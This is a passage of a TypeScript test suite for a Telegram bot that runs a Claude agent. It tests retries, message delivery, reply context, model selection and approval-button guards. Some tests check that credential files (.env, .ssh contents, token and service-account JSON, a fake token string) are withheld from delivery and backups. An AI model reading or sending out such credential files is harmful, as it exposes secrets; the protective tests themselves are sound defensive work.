test('memory survives new chats and project switches; OFF reaches the runner', async () => {
  const { bot, replies, calls } = await setup();
  await bot.handle(message('/memory remember Answer in Hindi'));
  await bot.handle(message('/new chat'));
  await bot.handle(message('/project other'));
  await bot.handle(message('/memory'));
  assert.match(replies.at(-1)!, /Answer in Hindi/);
  await bot.handle(message('/memory off'));
  await bot.handle(message('hello')); await bot.idle();
  assert.equal(calls.at(-1)?.memoryEnabled, false);
  await bot.handle(message('/memory clear'));
  assert.ok(!replies.at(-1)!.includes('Answer in Hindi'));
});


test('message tools bind to the owner and keep reply targets and last-message cutoff across text and voice steering', async () => {
  let began!: () => void, release!: () => void; const started = new Promise<void>(r => { began = r; }); const wait = new Promise<void>(r => { release = r; });
  let request!: AgentRequest;
  const { bot, sender, store } = await setup({ async run(r) { request = r; began(); await wait; return { session: 'message-tools', text: 'Done', cumulativeCost: 0 }; } }, { async transcribe() { return speech; } });
  const lists: unknown[] = [], deletes: unknown[] = [], adopted: number[] = [];
  Object.assign(sender, {
    async rememberBotReply(_chat: number, m: Message) { adopted.push(m.message_id!); return true; },
    listBotMessages(chat: number, options: unknown) { lists.push({ chat, options }); return { messages: [], total: 0 }; },
    async deleteBotMessages(chat: number, ids: number[], signal: AbortSignal) { deletes.push({ chat, ids }); assert.equal(signal.aborted, false); return { deleted: ids, alreadyMissing: [], failed: [] }; }
  });
  const target: Message = { ...message('Old status'), message_id: 45, from: { id: 123456 }, date: Math.floor(Date.now() / 1000) };
  try {
    await bot.handle({ ...message('Remove this obsolete reply'), message_id: 50, reply_to_message: target }); await started;
    assert.match(request.prompt, /Telegram reply target: bot message ID 45/);
    await request.workspace!.telegram!.list({ limit: 2 });
    assert.deepEqual(lists[0], { chat: 123, options: { limit: 2, messageId: undefined, beforeMessageId: 50, includeUi: undefined } });
    await request.workspace!.telegram!.delete([45]); assert.deepEqual(deletes, [{ chat: 123, ids: [45] }]);
    await bot.handle({ ...voice(), message_id: 70, reply_to_message: { ...target, message_id: 65 } });
    await request.steering!.settled(new AbortController().signal);
    assert.match(request.steering!.messages[0].text, /Telegram reply target: bot message ID 65/);
    await request.workspace!.telegram!.list({ limit: 2 });
    assert.deepEqual(lists[1], { chat: 123, options: { limit: 2, messageId: undefined, beforeMessageId: 70, includeUi: undefined } });
    await request.workspace!.telegram!.list({ include_current_task: true });
    assert.deepEqual(lists[2], { chat: 123, options: { limit: undefined, messageId: undefined, beforeMessageId: undefined, includeUi: undefined } });
    await bot.handle({ ...message('Remove it'), from: { id: 666 }, reply_to_message: target }); assert.deepEqual(adopted, [45, 65]);
  } finally { release(); await bot.idle(); }
  const saved = await StateStore.open(store.file); assert.equal(saved.data.tasks![0].messageContext!.replyToMessageId, 45); assert.equal(saved.data.tasks![0].steers![0].messageContext!.replyToMessageId, 65);
});


test('safety refusal is recorded distinctly without pausing unrelated future requests', async () => {
  const {AgentSafetyError}=await import('../src/agent.js');
  const {bot,store,replies}=await setup({async run(_r,emit){await emit({type:'session',id:'refused-session'});throw new AgentSafetyError('cyber');}});
  await bot.handle(message('Current task'));await bot.idle();
  assert.equal(store.data.tasks![0].status,'failed');assert.equal(store.data.tasks![0].failureKind,'safety_refusal');assert.ok(!store.data.queuePaused);
  assert.match(replies.join('\n'),/safety system stopped/);
  const reopened=await StateStore.open(store.file);assert.equal(reopened.data.tasks![0].failureKind,'safety_refusal');
});

test('W48-09: a busy API pauses briefly, keeps the task in place and retries it automatically with backoff', async () => {
  let runs = 0;
  const { bot, store } = await setup({ async run(_r, emit) { runs++; await emit({ type: 'session', id: 'busy-' + runs }); if (runs === 1) throw new AgentApiError('overloaded', 'Claude API is overloaded.'); return { text: 'Done after retry', session: 'busy-' + runs, cumulativeCost: 0 }; } });
  await bot.handle(message('make the sheet')); await bot.idle();
  assert.equal(store.data.queuePaused, true); assert.equal(store.data.queuePauseReason, 'api:overloaded');
  assert.equal(store.data.tasks!.length, 1); assert.equal(store.data.tasks![0].status, 'queued'); assert.equal(store.data.tasks![0].apiRetry?.attempts, 1);
  await bot.tick(new Date(Date.now() + 10_000)); await bot.idle(); assert.equal(runs, 1, 'waits for the backoff');
  await bot.tick(new Date(Date.now() + 31_000)); await bot.idle();
  assert.equal(runs, 2); assert.equal(store.data.tasks!.length, 1, 'the same task re-ran; no copy');
  assert.equal(store.data.tasks![0].status, 'completed'); assert.equal(store.data.queuePaused, false);
});
test('W48-09: transient retries stop after three, then the task waits for a healthy key; after six failed attempts it is kept for a manual Retry', async () => {
  let runs = 0;
  const { bot, panels, store, replies } = await setup({ async run(_r, emit) { runs++; await emit({ type: 'session', id: 'busy-' + runs }); throw new AgentApiError('overloaded', 'Claude API is overloaded.'); } });
  await bot.handle(message('make the sheet')); await bot.idle();
  for (let i = 0; i < 3; i++) { await bot.tick(new Date(Date.now() + 10 * 60_000)); await bot.idle(); }
  assert.equal(runs, 4); assert.equal(store.data.apiRetryAt, undefined, 'no timed retry after three');
  assert.equal(store.data.tasks![0].status, 'queued'); assert.match(replies.at(-1)!, /still failed after 3 retries.*queue is paused/i);
  await bot.tick(new Date(Date.now() + 60 * 60_000)); await bot.idle(); assert.equal(runs, 4, 'only a working key resumes it now');
  const keys = bot['keys'];
  await keys.success(keys.list()[0].id, 'check'); await bot.idle(); assert.equal(runs, 5);
  await keys.success(keys.list()[0].id, 'check'); await bot.idle(); assert.equal(runs, 6);
  assert.equal(store.data.tasks![0].status, 'failed'); assert.equal(store.data.tasks!.length, 1);
  assert.match(replies.join('\n'), /stopped retrying automatically after 6 failed attempts/);
  assert.ok(panels.at(-1)!.buttons.flat().some(b => b.callback_data === 'taskretry ' + store.data.tasks![0].id));
});
test('W48-09 / finding 3: a text-only API failure is re-run with a note to continue; after a real tool call it waits for Retry', async () => {
  const prompts: string[] = []; let runs = 0;
  const { bot, store, replies, panels } = await setup({ async run(r, emit) { runs++; prompts.push(r.prompt); await emit({ type: 'session', id: 'tools-' + runs });
    if (runs === 1) { await emit({ type: 'effect' }); await emit({ type: 'effect', tool: 'Read' }); throw new AgentApiError('billing_error', 'Billing'); }
    if (runs === 3) { await emit({ type: 'effect', tool: 'Bash' }); throw new AgentApiError('billing_error', 'Billing'); }
    return { text: 'done', session: 'tools-' + runs, cumulativeCost: 0 }; } });
  await bot.handle(message('run the reads')); await bot.idle();
  assert.equal(store.data.tasks![0].status, 'queued', 'answer text and read-only tools are no side effects: saved for the automatic re-run');
  const keys = bot['keys']; await keys.success(keys.list()[0].id, 'check'); await bot.idle();
  assert.equal(runs, 2); assert.match(prompts[1], /automatic re-run after a Claude API failure \(billing error\).*do not repeat/s); assert.match(prompts[1], /run the reads$/);
  assert.doesNotMatch(prompts[0], /Host notice/);
  await bot.handle(message('run the tools')); await bot.idle();
  const task = store.data.tasks!.at(-1)!;
  assert.equal(task.status, 'failed', 'a task that ran a command is never re-run automatically');
  assert.equal(task.apiRetry, undefined); assert.equal(store.data.queuePaused, true, 'a billing failure still pauses the queue');
  assert.match(replies.join('\n'), /had already used tools.*not re-run automatically.*tap Retry/s);
  assert.ok(panels.at(-1)!.buttons.flat().some(b => b.callback_data === 'taskretry ' + task.id));
  await keys.success(keys.list()[0].id, 'check'); await bot.idle();
  assert.equal(runs, 3, 'recovery does not re-run it'); assert.equal(task.status, 'failed');
});
test('M2: billing failures still pause the queue', async () => {
  const { bot, store } = await setup({ async run(_r, emit) { await emit({ type: 'session', id: 'bill' }); throw new AgentApiError('billing_error', 'Billing'); } });
  await bot.handle(message('make the sheet')); await bot.idle();
  assert.equal(store.data.queuePaused, true); assert.equal(store.data.tasks!.length, 1);
});
test('B1: an API pause records why, queues new messages and resumes when a key works again; owner pauses stay', async () => {
  let runs = 0; const prompts: string[] = [];
  const { bot, store, replies } = await setup({ async run(r, emit) { runs++; prompts.push(r.prompt); await emit({ type: 'session', id: 'bill-' + runs }); if (runs === 1) throw new AgentApiError('billing_error', 'Billing'); return { text: 'done', session: 'bill-' + runs, cumulativeCost: 0 }; } });
  await bot.handle(message('make the sheet')); await bot.idle();
  assert.equal(store.data.queuePaused, true); assert.equal(store.data.queuePauseReason, 'api:billing_error');
  await bot.handle(message('second job')); await bot.idle();
  assert.equal(runs, 1); assert.equal(store.data.tasks!.at(-1)!.status, 'queued'); assert.ok(replies.some(r => /Saved\. Claude credits ran out \(billing error\).*runs automatically/i.test(r)));
  const keys = bot['keys']; await keys.success(keys.list()[0].id, 'check'); await bot.idle();
  assert.ok(!store.data.queuePaused); assert.equal(store.data.queuePauseReason, undefined); assert.equal(runs, 3);
  assert.match(prompts[1], /make the sheet$/, 'the saved task runs first'); assert.equal(prompts[2], 'second job');
  assert.ok(store.data.tasks!.every(t => t.status === 'completed'));
  assert.ok(replies.some(r => /Claude API works again\. Running your saved task now: “make the sheet” · then 1 more queued message/.test(r)));
  await bot.automation.setPaused(true); await keys.success(keys.list()[0].id, 'check'); assert.equal(store.data.queuePaused, true, 'an owner pause is never lifted automatically');
});

test('pre-tool text (interim) is saved in the chat but never sent to Telegram; only the finished answer is', async () => {
  const { bot, replies, config } = await setup({ async run(_r, emit) {
    await emit({ type: 'session', id: 'interim-chat' });
    await emit({ type: 'interim', id: 'i1', text: 'The WhatsApp tool is not available right now.' });
    await emit({ type: 'commentary', id: 'c1', text: 'WhatsApp is connected: +91 92056 20096.' });
    return { text: 'WhatsApp is connected: +91 92056 20096.', session: 'interim-chat', cumulativeCost: 0 };
  } });
  await bot.handle(message('status')); await bot.idle();
  assert.ok(!replies.some(r => /not available right now/.test(r)), replies.join(' | '));
  assert.equal(replies.filter(r => /WhatsApp is connected/.test(r)).length, 1, 'the answer is sent once');
  const archive = await new ChatArchive(path.join(config.dataDir, 'bot/chats'), []).read('interim-chat');
  assert.ok(archive.some(t => t.text === 'The WhatsApp tool is not available right now.'), 'interim text stays in the saved chat');
});

test('N-a: a scheduled run keeps its in-between commentary out of Telegram and sends only the final answer', async () => {
  const { bot, replies, store } = await setup({ async run(_r, emit) {
    await emit({ type: 'session', id: 'sched-chat' }); await emit({ type: 'commentary', id: 'c1', text: '2d done, starting 2e' });
    await emit({ type: 'commentary', id: 'c2', text: 'Mutation check passed' }); return { text: 'Bot fix: 2e done', session: 'sched-chat', cumulativeCost: 0 };
  } });
  const automation = (bot as unknown as { automation: { enqueue(t: object): Promise<unknown> } }).automation;
  await automation.enqueue({ kind: 'agent', project: 'default', chatKey: 'schedule-abc', prompt: 'Scheduled work', interactive: false });
  await bot.tick(); await bot.idle();
  assert.equal(store.data.tasks!.at(-1)!.status, 'completed');
  assert.ok(replies.includes('Bot fix: 2e done'), replies.join(' | '));
  assert.ok(!replies.some(r => /2d done|Mutation check/.test(r)), replies.join(' | '));
  const archive = await new ChatArchive(path.join((bot as unknown as { config: { dataDir: string } }).config.dataDir, 'bot/chats'), []).read('sched-chat');
  assert.ok(archive.some(t => t.text === 'Mutation check passed'), 'commentary stays in the saved chat');
});

const waitFor = async (check: () => boolean) => { for (let i = 0; i < 400 && !check(); i++) await new Promise(r => setTimeout(r, 5)); return check(); };

test('A2: the final answer retries a failed send, and an answer Telegram keeps refusing is resent at the next task', async () => {
  let failures = 2; let n = 0;
  const { bot, sender, replies, store } = await setup({ async run(_request, emit) { n++; await emit({ type: 'session', id: 'retry-chat' }); return { text: 'Answer ' + n, session: 'retry-chat', cumulativeCost: 0 }; } });
  bot.answerRetryMs = [1, 1];
  const send = sender.send.bind(sender);
  sender.send = async (chat: number, text: string) => { if (/^Answer/.test(text) && failures-- > 0) throw new TelegramError(0); return send(chat, text); };
  await bot.handle(message('first')); await bot.idle();
  assert.equal(replies.filter(r => r === 'Answer 1').length, 1);
  failures = 3; await bot.handle(message('second')); await bot.idle();
  assert.ok(!replies.includes('Answer 2')); assert.deepEqual(store.data.unsentAnswers, ['Answer 2']);
  failures = 0; await bot.handle(message('third')); await bot.idle();
  assert.ok(replies.some(r => /Earlier answer[\s\S]*Answer 2/.test(r))); assert.ok(replies.includes('Answer 3'));
  assert.equal(store.data.unsentAnswers, undefined);
});

test('A3: files go out once the answer is final, deliver_file never sends them twice, and a photo timeout is not re-sent as a document', async () => {
  let release!: () => void; const hold = new Promise<void>(resolve => { release = resolve; });
  const { bot, sender, files } = await setup({ async run(request, emit) {
    await emit({ type: 'session', id: 'ship-chat' }); await mkdir(path.join(request.cwd, 'output'), { recursive: true });
    await writeFile(path.join(request.cwd, 'output', 'report.csv'), 'a,b'); await writeFile(path.join(request.cwd, 'output', 'chart.png'), 'png');
    await emit({ type: 'commentary', id: 'r1', text: 'Report ready' }); await emit({ type: 'answered' });
    await hold; // held open for helpers
    await request.workspace!.deliver('output/report.csv');
    return { text: 'Report ready', session: 'ship-chat', cumulativeCost: 0 };
  } });
  const photos: string[] = [];
  (sender as { sendPhoto?: (c: number, name: string) => Promise<void> }).sendPhoto = async (_c, name) => { photos.push(name); throw new TelegramError(0); };
  await bot.handle(message('make it'));
  assert.ok(await waitFor(() => files.includes('report.csv')), 'sent while the turn is still open');
  release(); await bot.idle();
  assert.deepEqual(files, ['report.csv']); assert.deepEqual(photos, ['chart.png']);
});

test('A3/A5: a failed task still sends its changed files, and a multi-part answer is not sent again', async () => {
  let n = 0;
  const { bot, files, replies } = await setup({ async run(request, emit) {
    n++; await emit({ type: 'session', id: 'multi-chat' });
    if (n === 1) { await mkdir(path.join(request.cwd, 'output'), { recursive: true }); await writeFile(path.join(request.cwd, 'output', 'partial.csv'), 'x'); throw new Error('boom'); }
    await emit({ type: 'commentary', id: 'm1', text: 'Part one.' }); await emit({ type: 'commentary', id: 'm2', text: 'Part two.' });
    return { text: 'Part one.\n\nPart two.', session: 'multi-chat', cumulativeCost: 0 };
  } });
  await bot.handle(message('fail')); await bot.idle();
  assert.ok(await waitFor(() => files.includes('partial.csv')));
  await bot.handle(message('multi')); await bot.idle();
  assert.equal(replies.filter(r => /Part one/.test(r)).length, 1); assert.ok(!replies.some(r => /Use \/files/.test(r)));
});

test('D1: 👀 only while a task runs (never on commands, never when idle), cleared once the answer is out; a failing reaction never blocks', async () => {
  let release!: () => void; let began!: () => void;
  const ready = new Promise<void>(resolve => { began = resolve; }); const wait = new Promise<void>(resolve => { release = resolve; }); const calls: AgentRequest[] = [];
  const { bot, sender } = await setup({ async run(r, emit) { calls.push(r); if (calls.length === 1) { began(); await wait; } await emit({ type: 'session', id: 'same-chat' }); return { session: 'same-chat', text: 'Done', cumulativeCost: 0 }; } });
  const reactions: [number, string | null | undefined][] = [];
  Object.assign(sender, { async react(_chat: number, id: number, emoji?: string | null) { reactions.push([id, emoji]); if (id === 4) throw new Error('reaction refused'); } });
  await bot.handle({ ...message('First'), message_id: 1 }); await ready;
  assert.deepEqual(reactions, [], 'no receipt when the bot was idle');
  await bot.handle({ ...message('Busy steer'), message_id: 2 }); await bot.handle({ ...message('/status'), message_id: 3 }); await bot.handle({ ...message('Another'), message_id: 4 });
  await new Promise(r => setTimeout(r, 5));
  assert.deepEqual(reactions.filter(r => r[1] === '👀').map(r => r[0]), [2, 4], 'busy messages get 👀, commands never');
  release(); await bot.idle();
  assert.deepEqual(reactions.filter(r => r[1] === null).map(r => r[0]).sort(), [2, 4], 'receipts are cleared after the answer');
  assert.ok(calls.length >= 1, 'a refused reaction does not stop the task');
});

test('D2: a reply carries who sent the target, its redacted text or the selected quote, and saves replied-to media', async () => {
  const { bot, calls, config, downloads } = await setup();
  await bot.handle({ ...message('fix this line'), reply_to_message: { ...message('line one ' + config.token + ' line two'), message_id: 7 } }); await bot.idle();
  assert.match(calls[0].prompt, /replied to your own earlier message \(owner\)/); assert.match(calls[0].prompt, /Its text:[\s\S]*line one \[REDACTED\] line two/);
  assert.ok(!calls[0].prompt.includes(config.token));
  await bot.handle({ ...message('only this part'), quote: { text: 'line two' }, reply_to_message: { ...message('line one, line two'), message_id: 8 } }); await bot.idle();
  assert.match(calls[1].prompt, /Selected part the owner quoted:\n<<<\nline two\n>>>/); assert.ok(!calls[1].prompt.includes('line one'));
  const botPhoto = { ...photo('chart'), from: { id: 123456, is_bot: true }, message_id: 9, date: 1, caption: 'Sales chart' } as Message;
  await bot.handle({ ...message('make it blue'), reply_to_message: botPhoto }); await bot.idle();
  assert.deepEqual(downloads, ['chart-large']);
  assert.match(calls[2].prompt, /replied to a bot message \(ID 9\)/); assert.match(calls[2].prompt, /Its caption:[\s\S]*Sales chart/); assert.match(calls[2].prompt, /saved at project path: uploads\/[\w-]+-photo\.jpg/);
});

test('D5: captionless files while a task runs steer it with their paths; an album timer is reset before a slow download', async () => {
  let release!: () => void; let began!: () => void;
  const ready = new Promise<void>(resolve => { began = resolve; }); const wait = new Promise<void>(resolve => { release = resolve; }); const calls: AgentRequest[] = [];
  const { bot, store, sender } = await setup({ async run(r, emit) { calls.push(r); if (calls.length === 1) { began(); await wait; } await emit({ type: 'session', id: 'same-chat' }); return { session: 'same-chat', text: 'Done', cumulativeCost: 0 }; } });
  bot.albumDelayMs = 20;
  await bot.handle(message('First')); await ready;
  await bot.handle(photo('loose')); await calls[0].steering!.settled(new AbortController().signal);
  assert.match(calls[0].steering!.messages[0].text, /without a caption while you work[\s\S]*uploads\/[\w-]+-photo\.jpg/);
  await bot.handle(photo('a', 'album-run')); await bot.handle(photo('b', 'album-run'));
  for (let i = 0; i < 200 && calls[0].steering!.messages.length < 2; i++) await new Promise(r => setTimeout(r, 5));
  await calls[0].steering!.settled(new AbortController().signal);
  assert.equal(calls[0].steering!.messages.length, 2); assert.equal((calls[0].steering!.messages[1].text.match(/uploads\//g) ?? []).length, 2, 'both album items in one steer');
  assert.ok(!store.data.batches!.some(b => b.status === 'collecting'), 'nothing parked');
  release(); await bot.idle();
  const download = sender.download; let slow = 0;
  sender.download = async (id: string) => { if (id.startsWith('s2')) await new Promise(r => setTimeout(r, 80)); slow++; return download(id); };
  await bot.handle({ ...photo('s1', 'album-slow'), caption: 'SLOW ALBUM' }); await bot.handle(photo('s2', 'album-slow'));
  for (let i = 0; i < 200 && calls.length < 2; i++) await new Promise(r => setTimeout(r, 5));
  await bot.idle(); assert.equal(slow, 2);
  assert.equal(calls.length, 2, 'one task for the slow album'); assert.equal((calls[1].prompt.match(/uploads\//g) ?? []).length, 2, 'slow item not left behind');
});

test('time-limit notice states the real elapsed time', () => {
  assert.equal(timeLimitNotice(47 * 60_000 + 10_000, 20 * 60_000), 'This task reached its time limit after 47 minutes (no activity for 20 minutes) and was stopped.');
  assert.match(timeLimitNotice(61_000, 60_000), /after 1 minute \(no activity for 1 minute\)/);
});

test('typing stops after the answer and resumes when an owner steer restarts work', async () => {
  let release!: () => void; let answered!: () => void;
  const ready = new Promise<void>(resolve => { answered = resolve; }); const wait = new Promise<void>(resolve => { release = resolve; });
  const { bot, sender } = await setup({ async run(_r, emit) { await emit({ type: 'session', id: 'typing-chat' }); await emit({ type: 'commentary', id: 'a', text: 'First answer' }); await emit({ type: 'answered' }); answered(); await wait; return { session: 'typing-chat', text: 'Done', cumulativeCost: 0 }; } });
  const typing: string[] = []; (sender as { typing: (chat: number, action?: string) => Promise<void> }).typing = async (_chat, action) => { typing.push(action ?? 'typing'); };
  await bot.handle(message('First')); await ready; typing.length = 0;
  await bot.handle(message('One more thing')); assert.ok(typing.includes('typing'), 'typing resumes for the steer');
  release(); await bot.idle();
});

test('E3: the Claude runner never resumes a legacy provider-* session id', () => {
  const latest = (id: string) => id === 'provider-1' ? 'claude-session' : undefined;
  assert.equal(resumeSession('claude-a', latest), 'claude-a');
  assert.equal(resumeSession('provider-1', latest), 'claude-session');
  assert.equal(resumeSession('provider-2', latest), undefined);
  assert.equal(resumeSession(undefined, latest), undefined);
});

test('E3: a chat whose newest version is a legacy provider-* id resumes its Claude version, with history as context', async () => {
  const { bot, store, calls, dataDir } = await setup();
  const archive = new ChatArchive(path.join(dataDir, 'bot', 'chats'), []);
  await bot.handle(message('first on Claude')); await bot.idle();
  const claudeId = store.data.sessions.default; assert.equal(claudeId, 'session-1');
  // The removed multi-provider runner answered the next turn under a provider-* id.
  await bot.sessions.bind(claudeId, 'provider-abc', 'default'); store.data.sessions.default = 'provider-abc';
  await archive.append('provider-abc', { role: 'assistant', text: 'Provider-era answer' });
  await bot.handle(message('continue')); await bot.idle();
  assert.equal(calls[1].session, 'session-1', 'never the provider-* id');
  assert.match(calls[1].resumeContext ?? '', /Provider-era answer/);
});

test('Claude-only: the /model menu lists Claude families only, and an old external choice runs the default Claude model', async () => {
  const { bot, store, calls, panels } = await setup();
  store.data.settings = { model: 'gemini-4-neon', effort: 'max', fast: false };
  await bot.handle(message('/model'));
  const labels = panels.at(-1)!.buttons.flat().map(b => b.text).join(' ');
  assert.match(labels, /Opus/); assert.doesNotMatch(labels, /Gemini|Grok|MiniMax|GPT|DeepSeek|Gemma/);
  assert.match(panels.at(-1)!.text, /Current: Opus 5\.5/);
  await bot.handle(message('/model gemini-4-neon'));
  assert.equal(store.data.settings.model, 'gemini-4-neon', 'an external model id is not a valid choice');
  await bot.handle(message('/efforts'));
  assert.match(panels.at(-1)!.text, /Current: max/);
  await bot.handle(message('Hello')); await bot.idle();
  assert.equal(calls[0].settings!.model, 'claude-opus-5-5'); assert.equal(calls[0].settings!.effort, 'max');
  // A queued task saved with an external model also runs Claude.
  await bot.automation.enqueue({ kind: 'agent', project: 'default', chatKey: 'draft-x', prompt: 'old queued task', settings: { model: 'openai/gpt-6.2-sol', effort: 'high', fast: true }, interactive: true });
  await bot.tick(); await bot.idle();
  assert.equal(calls.length, 2); assert.equal(calls[1].settings!.model, 'claude-opus-5-5'); assert.equal(calls[1].settings!.fast, true);
  await bot.handle(message('/model sonnet'));
  assert.deepEqual(store.data.settings, { model: 'claude-sonnet-5-5', effort: 'max', fast: false });
});

test('header shows typing while background work runs and stops when it ends (bots have no online status)', async () => {
  const { bot, sender } = await setup(); const typing: string[] = [];
  (sender as { typing: (chat: number, action?: string) => Promise<void> }).typing = async (_chat, action) => { typing.push(action ?? 'typing'); };
  const b = bot as unknown as { backgroundTypingMs: number; jobStatus: Map<string, unknown>; syncBackgroundTyping(): void };
  b.backgroundTypingMs = 10; b.jobStatus.set('job-1', {}); b.syncBackgroundTyping();
  await new Promise(r => setTimeout(r, 45));
  assert.ok(typing.length >= 3, 'typing repeats while a background job runs');
  b.jobStatus.delete('job-1'); b.syncBackgroundTyping(); const seen = typing.length;
  await new Promise(r => setTimeout(r, 40));
  assert.equal(typing.length, seen, 'typing stops when no background work is left');
});

test('R2-2: automatic output/ delivery never sends credential files and names what it skipped', async () => {
  const { bot, files, replies } = await setup({ async run(request, emit) {
    await emit({ type: 'session', id: 'cred-chat' }); await mkdir(path.join(request.cwd, 'output', '.ssh'), { recursive: true });
    for (const f of ['report.csv', 'token.json', 'service-account-prod.json', '.ssh/notes.txt']) await writeFile(path.join(request.cwd, 'output', f), 'x');
    return { text: 'Report ready', session: 'cred-chat', cumulativeCost: 0 };
  } });
  await bot.handle(message('make the report')); await bot.idle();
  assert.deepEqual(files, ['report.csv']);
  const note = replies.find(r => /credential file/.test(r))!;
  assert.match(note, /output\/token\.json/); assert.match(note, /output\/service-account-prod\.json/); assert.match(note, /output\/\.ssh\/notes\.txt/); assert.match(note, /\/get/);
});

test('R2-2: /backup files lists the credential-bearing project files it left out instead of failing', async () => {
  const { bot, files, replies, dataDir } = await setup(undefined, undefined, { BACKUP_ENCRYPTION_KEY: 'ab'.repeat(32) });
  const root = path.join(dataDir, 'workspaces', 'default'); await mkdir(root, { recursive: true });
  await writeFile(path.join(root, 'notes.txt'), 'plain'); await writeFile(path.join(root, '.env'), 'X=1'); await writeFile(path.join(root, 'creds.txt'), 'token ya29.' + 'a'.repeat(30));
  await bot.handle(message('/backup files'));
  assert.equal(files.length, 1); assert.match(files[0], /\.ctab$/);
  const text = replies.at(-1)!;
  assert.match(text, /Encrypted backup sent/); assert.match(text, /Not included \(2 credential-bearing project file/);
  assert.match(text, /default\/\.env \(credential file\)/); assert.match(text, /default\/creds\.txt \(contains a key or token\)/);
});

// ----- approval-guard.test.ts (folded into this file to keep an upgrade within the 40-file publish limit) -----
{
const message = (text: string): Message => ({ from: { id: 123 }, chat: { id: 123, type: 'private' }, text });

async function setup() {
  const dataDir = await mkdtemp(path.join(tmpdir(), 'tg-approval-guard-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'test-only', DATA_DIR: dataDir });
  const store = await StateStore.open(path.join(dataDir, 'bot', 'state.json'));
  const replies: string[] = [], panels: { text: string; buttons: Buttons; scope: string; id: number }[] = [], applied: ProfileChange[] = [];
  // Like Telegram: each scope has one current panel message; an edit (tapped panel) keeps its message id.
  const current = new Map<string, number>(); let next = 700;
  const sender = { async send(_c: number, text: string) { replies.push(text); }, async temporary() { return 1; }, async edit() {}, async remove() {}, async typing() {},
    async panel(_c: number, text: string, buttons: Buttons, editId?: number, scope = 'controls') { const id = editId ?? ++next; current.set(scope, id); panels.push({ text, buttons, scope, id }); replies.push(text); },
    panelMessageId(_c: number, scope: string) { return current.get(scope); },
    async sendFile() {}, async download() { return Buffer.from(''); },
    async botProfile() { return { id: 1, name: 'A', description: '', shortDescription: '', photoCount: 0 }; }, async applyProfile(change: ProfileChange) { applied.push(change); return ['name']; } };
  const bot = new Controller(config, store, sender, { async run() { return { text: 'done', session: 's', cumulativeCost: 0 }; } });
  const root = path.join(dataDir, 'proj'); await mkdir(root, { recursive: true }); await writeFile(path.join(root, 'me.jpg'), 'jpeg');
  const tap = (data: string, messageId: number | undefined) => bot.callback({ id: 'cb', from: { id: 123 }, message: { ...message(''), message_id: messageId }, data });
  return { bot, replies, panels, applied, sender, root, tap };
}

test('an approval button counts only on its tracked host panel; a forged button on any other message is ignored with a notice', async () => {
  const { bot, replies, applied, sender, root, tap } = await setup();
  const request = await bot.requestProfileChange(root, { name: 'Myra' });
  const panelId = sender.panelMessageId(123, 'profile-' + request.id)!;
  await tap('profileok ' + request.id, panelId + 50);
  assert.equal(applied.length, 0, 'a copied/forged button never approves'); assert.match(replies.at(-1)!, /not on the current approval message/);
  await tap('profileok ' + request.id, undefined); assert.equal(applied.length, 0);
  await tap('upgradeconfirm abcdef12', 999); assert.match(replies.at(-1)!, /not on the current approval message/);
  await tap('updateok deadbeef', 999); assert.match(replies.at(-1)!, /not on the current approval message/);
  await tap('profileok ' + request.id, panelId);
  assert.equal(applied.length, 1); assert.equal(applied[0].name, 'Myra');
});

test('typed commands and reply-keyboard text never approve; /memory clear asks for a tap first', async () => {
  const { bot, replies, applied, sender, root, tap, panels } = await setup();
  const request = await bot.requestProfileChange(root, { name: 'Typed' });
  // A reply-keyboard button sends its text as an ordinary owner message, exactly like typing it.
  for (const text of ['/profileok ' + request.id, '/upgradeconfirm abcdef12', '/planok deadbeef', '/updateok deadbeef', '/deupdateok deadbeef', '/restorebackup confirm', '/taskconfirm t1', '/purgeconfirm chat-1', '/ppurgeok deadbeef', '/renvapply 0123456789abcdef']) {
    await bot.handle(message(text));
    assert.match(replies.at(-1)!, /Approvals work only by tapping the button on the approval message/, text);
  }
  assert.equal(applied.length, 0);
  await bot.handle(message('/memory remember Keep this note'));
  await bot.handle(message('/memory clear'));
  assert.match(panels.at(-1)!.text, /Clear shared memory\?/); assert.equal(panels.at(-1)!.scope, 'memory-clear');
  await bot.handle(message('/memory')); assert.match(replies.at(-1)!, /Keep this note/, 'typed /memory clear did not clear');
  await bot.handle(message('/memory clear'));
  await tap('memory clear', 4242); await bot.handle(message('/memory')); assert.match(replies.at(-1)!, /Keep this note/, 'a tap elsewhere did not clear');
  await bot.handle(message('/memory clear'));
  await tap('memory clear', sender.panelMessageId(123, 'memory-clear'));
  await bot.handle(message('/memory')); assert.doesNotMatch(replies.at(-1)!, /Keep this note/);
});

test('WhatsApp: sends wait for a tap on the tracked wa- panel; typed, forged and model calls never send; tools and prompt are wired', async () => {
  const { bot, replies, sender, tap, root } = await setup();
  const sent: string[] = []; let handlers: Record<string, (a: unknown) => void> = {};
  bot.whatsappFactory = async ({ authDir }) => { await writeFile(path.join(authDir, 'creds.json'), JSON.stringify({ me: { id: '1@s.whatsapp.net' } })); return { registered: true, socket: {
    ev: { on: (e: string, h: (a: unknown) => void) => { handlers[e] = h; } }, user: { id: '919999999999@s.whatsapp.net' },
    async sendMessage(jid: string, c: Record<string, unknown>) { sent.push(`${jid}:${c.text}`); return { key: { id: 'S1' } }; },
    async requestPairingCode() { return 'ABCD1234'; }, async onWhatsApp() { return []; }, async groupFetchAllParticipating() { return {}; }, async logout() {}, end() {} } }; };
  const wa = bot.whatsapp()!;
  await wa.connect('qr'); handlers['connection.update']({ connection: 'open' }); await new Promise(r => setTimeout(r, 5));
  handlers['messaging-history.set']({ contacts: [{ id: '919876543210@s.whatsapp.net', name: 'Rahul' }], chats: [{ id: '919876543210@s.whatsapp.net', unreadCount: 1 }], messages: [] });
  // Through the real MCP tool layer, as the model would call it.
  const server = workspaceServer({ root, project: 'default', automation: new Automation(await StateStore.open(path.join(root, 's.json'))), deliver: async () => {}, backup: async () => {}, whatsapp: () => wa });
  const client = new Client({ name: 'wa', version: '1' }), [a, b] = InMemoryTransport.createLinkedPair();
  await server.instance.connect(b); await client.connect(a);
  const tools = (await client.listTools()).tools.map(t => t.name);
